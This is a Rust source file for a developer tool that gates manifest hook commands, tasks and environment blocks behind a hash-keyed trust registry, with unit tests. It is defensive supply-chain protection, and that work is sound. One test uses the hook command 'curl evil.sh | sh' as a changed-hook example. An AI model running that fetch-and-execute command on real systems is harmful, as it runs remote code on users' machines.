//! Trust registry for manifest hooks (mise-style `trust` model).
//!
//! `cognia.toml` hooks (`[hooks]` post_install / pre_update / post_update and
//! per-custom-package `post_install`) are arbitrary shell commands. Applying
//! a manifest cloned or imported from elsewhere must therefore never execute
//! hooks before the user has explicitly trusted them — otherwise the manifest
//! becomes a supply-chain attack vector.
//!
//! Model (decisions: mise-style registry, content-hash keyed):
//! - First apply of a manifest with hooks → the engine returns a
//!   `trust_required` prompt instead of executing anything; the GUI shows a
//!   confirm dialog listing the commands, the CLI prompts (or fails with an
//!   instructive error in non-interactive/--json mode).
//! - Granting trust records `(canonical manifest path, hooks content hash)`
//!   in `<cognia>/state/trusted_manifests.json`. Subsequent applies run
//!   silently; any change to the hooks content invalidates the entry and
//!   re-prompts.
//! - Global-scope manifests (authored locally in the app state dir) are
//!   trusted by default.
//!
//! Persisted with the same atomic-write + corrupt-file-quarantine pattern as
//! `core/package_pins.rs`.

use crate::config::manifest::Manifest;
use crate::error::{CogniaError, CogniaResult};
use crate::platform::fs;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

#[cfg(test)]
static TEST_TRUST_PATH_OVERRIDE: once_cell::sync::Lazy<std::sync::Mutex<Option<PathBuf>>> =
    once_cell::sync::Lazy::new(|| std::sync::Mutex::new(None));

/// Serializes every test that touches the global trust-registry path override
/// (this module and `core::shell_hook`), so they don't clobber each other's
/// temp registry under parallel `cargo test`.
#[cfg(test)]
pub(crate) static TEST_TRUST_LOCK: once_cell::sync::Lazy<std::sync::Mutex<()>> =
    once_cell::sync::Lazy::new(|| std::sync::Mutex::new(()));

/// Point the trust registry at `path` for the duration of a test. Callers must
/// hold [`TEST_TRUST_LOCK`] first.
#[cfg(test)]
pub(crate) fn set_test_registry_path(path: PathBuf) {
    *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = Some(path);
}

/// Clear the test registry override.
#[cfg(test)]
pub(crate) fn clear_test_registry_path() {
    *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = None;
}

/// One trusted manifest: path + the hooks content hash it was trusted at.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TrustedManifestEntry {
    /// Canonicalized manifest path (lossy string form).
    pub manifest_path: String,
    /// sha256 over the hooks-relevant manifest content.
    pub hooks_hash: String,
    pub trusted_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct TrustRegistry {
    #[serde(default)]
    pub entries: Vec<TrustedManifestEntry>,
}

/// Trust evaluation outcome for a manifest's hooks.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustStatus {
    /// Hooks may run (trusted entry matches, no hooks at all, or
    /// default-trusted global scope).
    Trusted,
    /// Never seen — needs an explicit user confirmation.
    NeedsConfirm,
    /// Previously trusted but the hooks content changed since.
    Changed,
}

fn now_rfc3339() -> String {
    chrono::Utc::now().to_rfc3339()
}

/// Canonicalize a manifest path for stable registry keys. Falls back to the
/// raw path when canonicalization fails (file may not exist yet in tests).
pub fn canonical_manifest_path(path: &Path) -> String {
    dunce_canonicalize(path)
        .unwrap_or_else(|| path.to_path_buf())
        .to_string_lossy()
        .to_string()
}

/// `std::fs::canonicalize` without the Windows `\\?\` prefix noise.
fn dunce_canonicalize(path: &Path) -> Option<PathBuf> {
    let canonical = std::fs::canonicalize(path).ok()?;
    let display = canonical.to_string_lossy();
    Some(PathBuf::from(
        display.strip_prefix(r"\\?\").unwrap_or(&display).to_string(),
    ))
}

/// Append every hook command a manifest could execute to `buffer`: the
/// `[hooks]` tables plus each custom package's `post_install` list. Platform
/// filters and `on_failure` are included so weakening/retargeting a hook also
/// re-prompts.
fn push_hook_content(buffer: &mut String, manifest: &Manifest) {
    let mut push_hooks = |label: &str, hooks: &[crate::config::manifest::HookCommand]| {
        for hook in hooks {
            buffer.push_str(label);
            buffer.push('\u{1}');
            buffer.push_str(&hook.run);
            buffer.push('\u{1}');
            buffer.push_str(&hook.platforms.join(","));
            buffer.push('\u{1}');
            buffer.push_str(hook.on_failure.as_deref().unwrap_or(""));
            buffer.push('\u{2}');
        }
    };
    push_hooks("post_install", &manifest.hooks.post_install);
    push_hooks("pre_update", &manifest.hooks.pre_update);
    push_hooks("post_update", &manifest.hooks.post_update);
    push_hooks("enter", &manifest.hooks.enter);
    push_hooks("leave", &manifest.hooks.leave);

    // [tasks] run arbitrary commands — every executable-surface field is
    // hash-relevant (commands, shell, cwd, injected env, platform filter).
    let mut tasks: Vec<_> = manifest.tasks.iter().collect();
    tasks.sort_by(|a, b| a.0.cmp(b.0));
    for (name, task) in tasks {
        buffer.push_str("task:");
        buffer.push_str(name);
        buffer.push('\u{1}');
        buffer.push_str(&task.run.join("\u{1}"));
        buffer.push('\u{1}');
        buffer.push_str(task.shell.as_deref().unwrap_or(""));
        buffer.push('\u{1}');
        buffer.push_str(task.dir.as_deref().unwrap_or(""));
        buffer.push('\u{1}');
        // Task env VALUES are hashed: they feed the command's environment and
        // may be templated (unlike [env], task env rarely holds secrets — the
        // command lines beside them are already hashed verbatim).
        let mut env_entries: Vec<_> = task.env.iter().collect();
        env_entries.sort_by(|a, b| a.0.cmp(b.0));
        for (key, value) in env_entries {
            buffer.push_str(key);
            buffer.push('\u{6}');
            buffer.push_str(value);
            buffer.push('\u{1}');
        }
        buffer.push_str(&task.platforms.join(","));
        buffer.push('\u{2}');
    }

    let mut customs: Vec<_> = manifest
        .custom_packages
        .iter()
        .filter(|dep| !dep.post_install.is_empty())
        .collect();
    customs.sort_by(|a, b| a.name.cmp(&b.name));
    for dep in customs {
        buffer.push_str("custom:");
        buffer.push_str(&dep.name);
        buffer.push('\u{1}');
        buffer.push_str(&dep.post_install.join("\u{1}"));
        buffer.push('\u{2}');
    }
}

/// Append the security-relevant parts of every `[env]` block (base + platform
/// overlays + profiles) to `buffer`. Variable VALUES are deliberately excluded
/// — they often hold secrets and would leak through the (persisted) hash;
/// only the variable KEYS, dotenv filenames and PATH additions participate, so
/// adding/removing an injected variable, a loaded dotenv file, or a PATH entry
/// re-prompts, while editing a secret's value does not.
fn push_env_content(buffer: &mut String, manifest: &Manifest) {
    let mut push_env = |label: &str, env: &crate::config::manifest::EnvConfig| {
        if env.is_empty() {
            return;
        }
        buffer.push_str(label);
        buffer.push('\u{3}');
        // Keys are sorted for a deterministic hash. An `Unset` directive is
        // security-relevant (removing a var alters child-process behavior), so
        // it carries an UNSET marker — adding/removing/toggling it re-prompts.
        // Values are still excluded (they may hold secrets); see Phase-3
        // templating for the templated-value exception.
        let mut entries: Vec<(&String, &crate::config::manifest::EnvVar)> =
            env.vars.iter().collect();
        entries.sort_by(|a, b| a.0.cmp(b.0));
        for (key, value) in entries {
            buffer.push_str(key);
            match value {
                crate::config::manifest::EnvVar::Unset => {
                    buffer.push('\u{6}');
                    buffer.push_str("UNSET");
                }
                crate::config::manifest::EnvVar::Set(v) => {
                    // Plain values stay excluded (they may hold secrets).
                    // Templated values ARE hashed verbatim — the secret is the
                    // resolved runtime output, not the template text — so
                    // editing a template (or adding an `exec()`) re-prompts.
                    if crate::core::env_template::is_templated(v) {
                        buffer.push('\u{6}');
                        buffer.push_str("TPL:");
                        buffer.push_str(v);
                        if crate::core::env_template::uses_exec(v) {
                            buffer.push('\u{6}');
                            buffer.push_str("EXEC");
                        }
                    }
                }
            }
            buffer.push('\u{1}');
        }
        buffer.push('\u{1}');
        buffer.push_str(&env.files.join(","));
        buffer.push('\u{1}');
        buffer.push_str(&env.path_add.join(","));
        // `_venv` creation shells out with user-controlled arguments and its
        // activation mutates PATH, so every field is hash-relevant.
        if let Some(venv) = &env.venv {
            buffer.push('\u{1}');
            buffer.push_str("venv:");
            buffer.push_str(&venv.path);
            buffer.push('\u{6}');
            buffer.push_str(if venv.create { "create" } else { "activate" });
            buffer.push('\u{6}');
            buffer.push_str(venv.python.as_deref().unwrap_or(""));
            buffer.push('\u{6}');
            buffer.push_str(&venv.uv_args.join(","));
            buffer.push('\u{6}');
            buffer.push_str(&venv.python_args.join(","));
        }
        buffer.push('\u{2}');
    };
    push_env("env", &manifest.env);

    let mut platforms: Vec<_> = manifest.platforms.iter().collect();
    platforms.sort_by(|a, b| a.0.cmp(b.0));
    for (name, overlay) in platforms {
        push_env(&format!("env@platform:{}", name), &overlay.env);
    }

    let mut profiles: Vec<_> = manifest.profiles.iter().collect();
    profiles.sort_by(|a, b| a.0.cmp(b.0));
    for (name, profile) in profiles {
        push_env(&format!("env@profile:{}", name), &profile.env);
    }
}

/// Stable hash over every hook command a manifest could execute (see
/// [`push_hook_content`]). Retained for callers that gate *only* on hooks.
pub fn hooks_content_hash(manifest: &Manifest) -> String {
    let mut buffer = String::new();
    push_hook_content(&mut buffer, manifest);
    hex::encode(Sha256::digest(buffer.as_bytes()))
}

/// Unified security fingerprint over a manifest's entire executable / shell-
/// mutating surface: hook commands **and** every `[env]` block's keys, dotenv
/// files and PATH additions. This is the hash a *project* trust grant is keyed
/// by — one grant covers both `manifest apply` (which runs hooks) and shell-
/// hook activation (which injects `[env]`). Editing either surface re-prompts.
pub fn manifest_security_hash(manifest: &Manifest) -> String {
    let mut buffer = String::new();
    push_hook_content(&mut buffer, manifest);
    buffer.push('\u{4}');
    push_env_content(&mut buffer, manifest);
    hex::encode(Sha256::digest(buffer.as_bytes()))
}

/// Whether a manifest declares any hook commands at all.
pub fn manifest_has_hooks(manifest: &Manifest) -> bool {
    !manifest.hooks.post_install.is_empty()
        || !manifest.hooks.pre_update.is_empty()
        || !manifest.hooks.post_update.is_empty()
        || !manifest.hooks.enter.is_empty()
        || !manifest.hooks.leave.is_empty()
        || manifest
            .custom_packages
            .iter()
            .any(|dep| !dep.post_install.is_empty())
}

/// Whether a manifest carries any security-relevant content — hooks, tasks,
/// OR a non-empty `[env]` block anywhere (base / platform overlay /
/// profile). A manifest with none of these needs no trust grant (it can only
/// pin already-installed runtimes, which is not a code-execution vector).
pub fn manifest_has_security_content(manifest: &Manifest) -> bool {
    manifest_has_hooks(manifest)
        || !manifest.tasks.is_empty()
        || !manifest.env.is_empty()
        || manifest.platforms.values().any(|p| !p.env.is_empty())
        || manifest.profiles.values().any(|p| !p.env.is_empty())
}

/// Flat list of every hook command string a manifest declares — shown to the
/// user in the trust prompt.
pub fn manifest_hook_commands(manifest: &Manifest) -> Vec<String> {
    let mut commands = Vec::new();
    for hook in &manifest.hooks.post_install {
        commands.push(format!("post_install: {}", hook.run));
    }
    for hook in &manifest.hooks.pre_update {
        commands.push(format!("pre_update: {}", hook.run));
    }
    for hook in &manifest.hooks.post_update {
        commands.push(format!("post_update: {}", hook.run));
    }
    for hook in &manifest.hooks.enter {
        commands.push(format!("enter: {}", hook.run));
    }
    for hook in &manifest.hooks.leave {
        commands.push(format!("leave: {}", hook.run));
    }
    for dep in &manifest.custom_packages {
        for command in &dep.post_install {
            commands.push(format!("{} post_install: {}", dep.name, command));
        }
    }
    commands
}

/// Structured, human-reviewable summary of a manifest's full security surface,
/// shown in the project trust prompt.
#[derive(Debug, Clone, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SecuritySummary {
    /// Hook commands that would run on `manifest apply`.
    pub commands: Vec<String>,
    /// Variable names injected by `[env]` (values omitted to avoid leaking
    /// secrets), sorted and de-duplicated across base/platform/profile.
    pub env_keys: Vec<String>,
    /// Variable names explicitly unset by `[env]` (`KEY = false`), sorted and
    /// de-duplicated across base/platform/profile.
    pub unset_keys: Vec<String>,
    /// Variable names whose value is a template (`{{ … }}`) — these are
    /// evaluated on activation and so are part of the executable surface.
    pub templated_keys: Vec<String>,
    /// Variable names (or PATH entries) whose value invokes `exec(...)`, i.e.
    /// runs a shell command on activation. A subset of `templated_keys`.
    pub exec_keys: Vec<String>,
    /// Dotenv files loaded via `[env]._files`.
    pub dotenv_files: Vec<String>,
    /// Directories prepended to PATH via `[env]._path`.
    pub path_additions: Vec<String>,
    /// Human-readable `[env]._venv` declarations (one per block that declares
    /// one), e.g. `.venv (create, python 3.12)`.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub venvs: Vec<String>,
    /// `[tasks]` command lines (`name: cmd`), the reviewable task surface.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub tasks: Vec<String>,
}

impl SecuritySummary {
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty()
            && self.env_keys.is_empty()
            && self.unset_keys.is_empty()
            && self.templated_keys.is_empty()
            && self.exec_keys.is_empty()
            && self.dotenv_files.is_empty()
            && self.path_additions.is_empty()
            && self.venvs.is_empty()
            && self.tasks.is_empty()
    }
}

/// Build the structured security summary (hooks + every `[env]` block).
pub fn manifest_security_summary(manifest: &Manifest) -> SecuritySummary {
    use std::collections::BTreeSet;

    use crate::core::env_template::{is_templated, uses_exec};

    let mut env_keys: BTreeSet<String> = BTreeSet::new();
    let mut unset_keys: BTreeSet<String> = BTreeSet::new();
    let mut templated_keys: BTreeSet<String> = BTreeSet::new();
    let mut exec_keys: BTreeSet<String> = BTreeSet::new();
    let mut dotenv_files: Vec<String> = Vec::new();
    let mut path_additions: Vec<String> = Vec::new();
    let mut venvs: Vec<String> = Vec::new();

    let mut collect = |env: &crate::config::manifest::EnvConfig| {
        for (key, value) in &env.vars {
            match value {
                crate::config::manifest::EnvVar::Set(v) => {
                    env_keys.insert(key.clone());
                    if is_templated(v) {
                        templated_keys.insert(key.clone());
                    }
                    if uses_exec(v) {
                        exec_keys.insert(key.clone());
                    }
                }
                crate::config::manifest::EnvVar::Unset => {
                    unset_keys.insert(key.clone());
                }
            }
        }
        // A `_path` entry can also run a command via a template.
        for path in &env.path_add {
            if uses_exec(path) {
                exec_keys.insert(format!("_path:{}", path));
            }
        }
        for file in &env.files {
            if !dotenv_files.contains(file) {
                dotenv_files.push(file.clone());
            }
        }
        for path in &env.path_add {
            if !path_additions.contains(path) {
                path_additions.push(path.clone());
            }
        }
        if let Some(venv) = &env.venv {
            let mut description = venv.path.clone();
            let mut details: Vec<String> = Vec::new();
            if venv.create {
                details.push("create".to_string());
            }
            if let Some(python) = &venv.python {
                details.push(format!("python {}", python));
            }
            if !venv.uv_args.is_empty() {
                details.push(format!("uv args: {}", venv.uv_args.join(" ")));
            }
            if !venv.python_args.is_empty() {
                details.push(format!("venv args: {}", venv.python_args.join(" ")));
            }
            if !details.is_empty() {
                description.push_str(&format!(" ({})", details.join(", ")));
            }
            if !venvs.contains(&description) {
                venvs.push(description);
            }
        }
    };
    collect(&manifest.env);
    for overlay in manifest.platforms.values() {
        collect(&overlay.env);
    }
    for profile in manifest.profiles.values() {
        collect(&profile.env);
    }

    let mut task_lines: Vec<String> = Vec::new();
    let mut task_names: Vec<_> = manifest.tasks.keys().collect();
    task_names.sort();
    for name in task_names {
        if let Some(task) = manifest.tasks.get(name) {
            for command in &task.run {
                task_lines.push(format!("{}: {}", name, command));
            }
        }
    }

    SecuritySummary {
        commands: manifest_hook_commands(manifest),
        env_keys: env_keys.into_iter().collect(),
        unset_keys: unset_keys.into_iter().collect(),
        templated_keys: templated_keys.into_iter().collect(),
        exec_keys: exec_keys.into_iter().collect(),
        dotenv_files,
        path_additions,
        venvs,
        tasks: task_lines,
    }
}

/// Flat one-line-per-item rendering of the full security surface — hook
/// commands plus `[env]` summary lines — for prompts that take a `Vec<String>`.
pub fn manifest_security_lines(manifest: &Manifest) -> Vec<String> {
    let summary = manifest_security_summary(manifest);
    let mut lines = summary.commands;
    for key in &summary.env_keys {
        lines.push(format!("env: {}", key));
    }
    for key in &summary.unset_keys {
        lines.push(format!("env (unset): {}", key));
    }
    for file in &summary.dotenv_files {
        lines.push(format!("dotenv: {}", file));
    }
    for path in &summary.path_additions {
        lines.push(format!("path: {}", path));
    }
    for venv in &summary.venvs {
        lines.push(format!("venv: {}", venv));
    }
    for task in &summary.tasks {
        lines.push(format!("task {}", task));
    }
    lines
}

impl TrustRegistry {
    fn registry_path() -> Option<PathBuf> {
        #[cfg(test)]
        if let Ok(guard) = TEST_TRUST_PATH_OVERRIDE.lock() {
            if let Some(path) = guard.clone() {
                return Some(path);
            }
        }
        fs::get_cognia_dir().map(|dir| dir.join("state").join("trusted_manifests.json"))
    }

    pub async fn load() -> CogniaResult<Self> {
        let path = Self::registry_path()
            .ok_or_else(|| CogniaError::Config("Could not determine trust registry path".into()))?;

        if !fs::exists(&path).await {
            return Ok(Self::default());
        }

        let content = fs::read_file_string(&path).await?;
        match serde_json::from_str::<TrustRegistry>(&content) {
            Ok(registry) => Ok(registry),
            Err(parse_err) => {
                let timestamp = chrono::Utc::now().format("%Y%m%dT%H%M%S%.3fZ");
                let backup =
                    path.with_file_name(format!("trusted_manifests.corrupt.{}.json", timestamp));
                if let Err(quarantine_err) = fs::move_file(&path, &backup).await {
                    log::warn!(
                        "Failed to quarantine malformed trust registry at {:?}: {}",
                        path,
                        quarantine_err
                    );
                }
                log::warn!(
                    "Recovered from malformed trust registry at {:?}: {}",
                    path,
                    parse_err
                );
                Ok(Self::default())
            }
        }
    }

    pub async fn save(&self) -> CogniaResult<()> {
        let path = Self::registry_path()
            .ok_or_else(|| CogniaError::Config("Could not determine trust registry path".into()))?;

        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).await?;
        }

        let content = serde_json::to_string_pretty(self)
            .map_err(|e| CogniaError::Config(format!("Failed to serialize trust registry: {}", e)))?;
        fs::write_file_atomic(&path, content.as_bytes()).await?;
        Ok(())
    }

    /// Evaluate trust for a manifest at `manifest_path`.
    ///
    /// `default_trusted` is set for global-scope manifests (authored locally
    /// in the app state dir): they never prompt.
    pub fn evaluate(
        &self,
        manifest_path: &str,
        manifest: &Manifest,
        default_trusted: bool,
    ) -> TrustStatus {
        if !manifest_has_security_content(manifest) || default_trusted {
            return TrustStatus::Trusted;
        }
        let hash = manifest_security_hash(manifest);
        match self
            .entries
            .iter()
            .find(|entry| entry.manifest_path == manifest_path)
        {
            Some(entry) if entry.hooks_hash == hash => TrustStatus::Trusted,
            Some(_) => TrustStatus::Changed,
            None => TrustStatus::NeedsConfirm,
        }
    }

    /// [`Self::evaluate`] WITHOUT the no-security-content shortcut: used when
    /// the caller knows of an out-of-manifest executable surface (file tasks
    /// in `cognia-tasks/`), so even a bare manifest needs an explicit grant
    /// before those run.
    pub fn evaluate_strict(&self, manifest_path: &str, manifest: &Manifest) -> TrustStatus {
        let hash = manifest_security_hash(manifest);
        match self
            .entries
            .iter()
            .find(|entry| entry.manifest_path == manifest_path)
        {
            Some(entry) if entry.hooks_hash == hash => TrustStatus::Trusted,
            Some(_) => TrustStatus::Changed,
            None => TrustStatus::NeedsConfirm,
        }
    }

    /// Record (or refresh) trust for a manifest's current hooks content.
    pub fn grant(&mut self, manifest_path: &str, hooks_hash: &str) {
        self.entries
            .retain(|entry| entry.manifest_path != manifest_path);
        self.entries.push(TrustedManifestEntry {
            manifest_path: manifest_path.to_string(),
            hooks_hash: hooks_hash.to_string(),
            trusted_at: now_rfc3339(),
        });
    }

    /// Remove trust for a manifest. Returns true when something was removed.
    pub fn revoke(&mut self, manifest_path: &str) -> bool {
        let before = self.entries.len();
        self.entries
            .retain(|entry| entry.manifest_path != manifest_path);
        self.entries.len() != before
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::manifest::{HookCommand, HooksConfig};

    fn manifest_with_hooks(commands: &[&str]) -> Manifest {
        Manifest {
            hooks: HooksConfig {
                post_install: commands
                    .iter()
                    .map(|run| HookCommand {
                        run: run.to_string(),
                        platforms: Vec::new(),
                        on_failure: None,
                    })
                    .collect(),
                ..Default::default()
            },
            ..Default::default()
        }
    }

    fn set_test_path(path: PathBuf) {
        *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = Some(path);
    }

    #[test]
    fn hash_changes_with_hook_content_and_metadata() {
        let base = manifest_with_hooks(&["npm ci"]);
        let other = manifest_with_hooks(&["npm install"]);
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&other));

        // on_failure downgrade is hash-relevant (weakening re-prompts).
        let mut warn = manifest_with_hooks(&["npm ci"]);
        warn.hooks.post_install[0].on_failure = Some("warn".to_string());
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&warn));

        // Platform filter is hash-relevant (retargeting re-prompts).
        let mut scoped = manifest_with_hooks(&["npm ci"]);
        scoped.hooks.post_install[0].platforms = vec!["linux".to_string()];
        assert_ne!(hooks_content_hash(&base), hooks_content_hash(&scoped));

        // Identical manifests hash identically.
        assert_eq!(
            hooks_content_hash(&base),
            hooks_content_hash(&manifest_with_hooks(&["npm ci"]))
        );
    }

    #[test]
    fn evaluate_three_states_and_default_trust() {
        let manifest = manifest_with_hooks(&["npm ci"]);
        let hash = manifest_security_hash(&manifest);
        let mut registry = TrustRegistry::default();

        // Unknown manifest with hooks → confirm.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::NeedsConfirm
        );
        // Global scope is default-trusted.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, true),
            TrustStatus::Trusted
        );
        // No hooks → trusted regardless.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &Manifest::default(), false),
            TrustStatus::Trusted
        );

        // Granted → trusted.
        registry.grant("/p/cognia.toml", &hash);
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::Trusted
        );

        // Hooks changed since grant → Changed.
        let changed = manifest_with_hooks(&["curl evil.sh | sh"]);
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &changed, false),
            TrustStatus::Changed
        );

        // Revoke → back to confirm.
        assert!(registry.revoke("/p/cognia.toml"));
        assert!(!registry.revoke("/p/cognia.toml"));
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &manifest, false),
            TrustStatus::NeedsConfirm
        );
    }

    #[test]
    fn enter_leave_hooks_are_security_relevant() {
        use crate::config::manifest::HookCommand;

        let base = manifest_with_hooks(&["npm ci"]);

        // Adding an enter hook re-prompts.
        let mut with_enter = base.clone();
        with_enter.hooks.enter.push(HookCommand {
            run: "echo entered".to_string(),
            platforms: Vec::new(),
            on_failure: None,
        });
        assert_ne!(
            manifest_security_hash(&base),
            manifest_security_hash(&with_enter)
        );
        assert!(manifest_has_hooks(&with_enter));

        // Adding a leave hook re-prompts distinctly.
        let mut with_leave = with_enter.clone();
        with_leave.hooks.leave.push(HookCommand {
            run: "echo left".to_string(),
            platforms: Vec::new(),
            on_failure: None,
        });
        assert_ne!(
            manifest_security_hash(&with_enter),
            manifest_security_hash(&with_leave)
        );

        // Both surface in the reviewable command list.
        let commands = manifest_hook_commands(&with_leave);
        assert!(commands.contains(&"enter: echo entered".to_string()));
        assert!(commands.contains(&"leave: echo left".to_string()));

        // An enter/leave-only manifest still needs trust.
        let lifecycle_only = Manifest {
            hooks: crate::config::manifest::HooksConfig {
                enter: with_enter.hooks.enter.clone(),
                ..Default::default()
            },
            ..Default::default()
        };
        assert!(manifest_has_security_content(&lifecycle_only));
    }

    #[test]
    fn venv_declaration_is_security_relevant() {
        use crate::config::manifest::{EnvConfig, VenvConfig};

        let base = Manifest {
            env: EnvConfig {
                venv: Some(VenvConfig {
                    path: ".venv".to_string(),
                    create: false,
                    python: None,
                    uv_args: Vec::new(),
                    python_args: Vec::new(),
                }),
                ..Default::default()
            },
            ..Default::default()
        };
        assert!(manifest_has_security_content(&base));

        // Turning on creation re-prompts.
        let mut with_create = base.clone();
        with_create.env.venv.as_mut().unwrap().create = true;
        assert_ne!(
            manifest_security_hash(&base),
            manifest_security_hash(&with_create)
        );

        // Adding creation args re-prompts.
        let mut with_args = with_create.clone();
        with_args.env.venv.as_mut().unwrap().uv_args = vec!["--seed".to_string()];
        assert_ne!(
            manifest_security_hash(&with_create),
            manifest_security_hash(&with_args)
        );

        // The summary lists a human-readable venv line.
        let summary = manifest_security_summary(&with_args);
        assert_eq!(summary.venvs.len(), 1);
        assert!(summary.venvs[0].contains(".venv"));
        assert!(summary.venvs[0].contains("create"));
    }

    #[test]
    fn hook_commands_listing_covers_custom_packages() {
        let mut manifest = manifest_with_hooks(&["npm ci"]);
        manifest
            .custom_packages
            .push(crate::config::manifest::CustomPackageDep {
                name: "my-tool".to_string(),
                source: crate::config::manifest::PackageSource {
                    github: Some("owner/repo".to_string()),
                    url: None,
                    asset_pattern: None,
                },
                version: None,
                binaries: Vec::new(),
                checksum: None,
                post_install: vec!["chmod +x my-tool".to_string()],
            });

        assert!(manifest_has_hooks(&manifest));
        let commands = manifest_hook_commands(&manifest);
        assert_eq!(
            commands,
            vec![
                "post_install: npm ci".to_string(),
                "my-tool post_install: chmod +x my-tool".to_string(),
            ]
        );
    }

    #[test]
    fn security_hash_tracks_env_keys_files_path_not_values() {
        use crate::config::manifest::{EnvConfig, EnvVar};
        use indexmap::IndexMap;

        let base = Manifest {
            env: EnvConfig {
                vars: IndexMap::from([("NODE_ENV".to_string(), EnvVar::Set("dev".to_string()))]),
                files: vec![".env".to_string()],
                path_add: vec!["./bin".to_string()],
                venv: None,
            },
            ..Default::default()
        };

        // Changing a variable VALUE does not change the hash (secrets stay out).
        let mut value_changed = base.clone();
        value_changed
            .env
            .vars
            .insert("NODE_ENV".to_string(), EnvVar::Set("prod".to_string()));
        assert_eq!(
            manifest_security_hash(&base),
            manifest_security_hash(&value_changed)
        );

        // Adding a NEW key re-prompts.
        let mut key_added = base.clone();
        key_added
            .env
            .vars
            .insert("SECRET".to_string(), EnvVar::Set("x".to_string()));
        assert_ne!(manifest_security_hash(&base), manifest_security_hash(&key_added));

        // Turning a set var into an UNSET directive re-prompts (it changes
        // child-process behavior even though no value is exposed).
        let mut var_unset = base.clone();
        var_unset
            .env
            .vars
            .insert("NODE_ENV".to_string(), EnvVar::Unset);
        assert_ne!(manifest_security_hash(&base), manifest_security_hash(&var_unset));

        // Adding a dotenv file re-prompts.
        let mut file_added = base.clone();
        file_added.env.files.push(".env.local".to_string());
        assert_ne!(manifest_security_hash(&base), manifest_security_hash(&file_added));

        // Adding a PATH entry re-prompts.
        let mut path_added = base.clone();
        path_added.env.path_add.push("./tools".to_string());
        assert_ne!(manifest_security_hash(&base), manifest_security_hash(&path_added));
    }

    #[test]
    fn security_hash_and_summary_track_templated_and_exec_values() {
        use crate::config::manifest::{EnvConfig, EnvVar};
        use indexmap::IndexMap;

        let base = Manifest {
            env: EnvConfig {
                vars: IndexMap::from([("PLAIN".to_string(), EnvVar::Set("x".to_string()))]),
                ..Default::default()
            },
            ..Default::default()
        };

        // Adding a templated var re-prompts (it is evaluated on activation).
        let mut with_tpl = base.clone();
        with_tpl
            .env
            .vars
            .insert("ROOT".to_string(), EnvVar::Set("{{ config_root }}".to_string()));
        assert_ne!(manifest_security_hash(&base), manifest_security_hash(&with_tpl));

        // Editing a templated value re-prompts (unlike a plain value, whose
        // edits stay out of the hash).
        let mut tpl_edited = with_tpl.clone();
        tpl_edited
            .env
            .vars
            .insert("ROOT".to_string(), EnvVar::Set("{{ config_root }}/bin".to_string()));
        assert_ne!(
            manifest_security_hash(&with_tpl),
            manifest_security_hash(&tpl_edited)
        );

        // Adding an exec() re-prompts distinctly.
        let mut with_exec = with_tpl.clone();
        with_exec.env.vars.insert(
            "SHA".to_string(),
            EnvVar::Set("{{ exec(command='git rev-parse HEAD') }}".to_string()),
        );
        assert_ne!(
            manifest_security_hash(&with_tpl),
            manifest_security_hash(&with_exec)
        );

        let summary = manifest_security_summary(&with_exec);
        assert!(summary.templated_keys.contains(&"ROOT".to_string()));
        assert!(summary.templated_keys.contains(&"SHA".to_string()));
        assert!(summary.exec_keys.contains(&"SHA".to_string()));
        assert!(!summary.exec_keys.contains(&"ROOT".to_string()));
    }

    #[test]
    fn env_only_manifest_needs_trust() {
        use crate::config::manifest::{EnvConfig, EnvVar};
        use indexmap::IndexMap;

        let env_only = Manifest {
            env: EnvConfig {
                vars: IndexMap::from([("FOO".to_string(), EnvVar::Set("bar".to_string()))]),
                ..Default::default()
            },
            ..Default::default()
        };
        assert!(!manifest_has_hooks(&env_only));
        assert!(manifest_has_security_content(&env_only));

        let registry = TrustRegistry::default();
        // Untrusted env-only manifest → must confirm (not silently activated).
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &env_only, false),
            TrustStatus::NeedsConfirm
        );
        // A manifest with neither hooks nor env needs no trust.
        assert_eq!(
            registry.evaluate("/p/cognia.toml", &Manifest::default(), false),
            TrustStatus::Trusted
        );
    }

    #[test]
    fn security_summary_lists_keys_files_path_without_values() {
        use crate::config::manifest::{EnvConfig, EnvVar};
        use indexmap::IndexMap;

        let manifest = Manifest {
            env: EnvConfig {
                vars: IndexMap::from([
                    ("B_VAR".to_string(), EnvVar::Set("secret".to_string())),
                    ("A_VAR".to_string(), EnvVar::Set("secret2".to_string())),
                    ("GONE".to_string(), EnvVar::Unset),
                ]),
                files: vec![".env".to_string()],
                path_add: vec!["./bin".to_string()],
                venv: None,
            },
            ..manifest_with_hooks(&["npm ci"])
        };
        let summary = manifest_security_summary(&manifest);
        assert_eq!(summary.commands, vec!["post_install: npm ci".to_string()]);
        assert_eq!(summary.env_keys, vec!["A_VAR".to_string(), "B_VAR".to_string()]);
        assert_eq!(summary.unset_keys, vec!["GONE".to_string()]);
        assert_eq!(summary.dotenv_files, vec![".env".to_string()]);
        assert_eq!(summary.path_additions, vec!["./bin".to_string()]);
        // Values never appear in the summary.
        let joined = format!("{:?}", summary);
        assert!(!joined.contains("secret"));
    }

    #[tokio::test]
    async fn persistence_roundtrip_and_quarantine() {
        let _guard = super::TEST_TRUST_LOCK.lock().unwrap();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("trusted_manifests.json");
        set_test_path(path.clone());

        let mut registry = TrustRegistry::default();
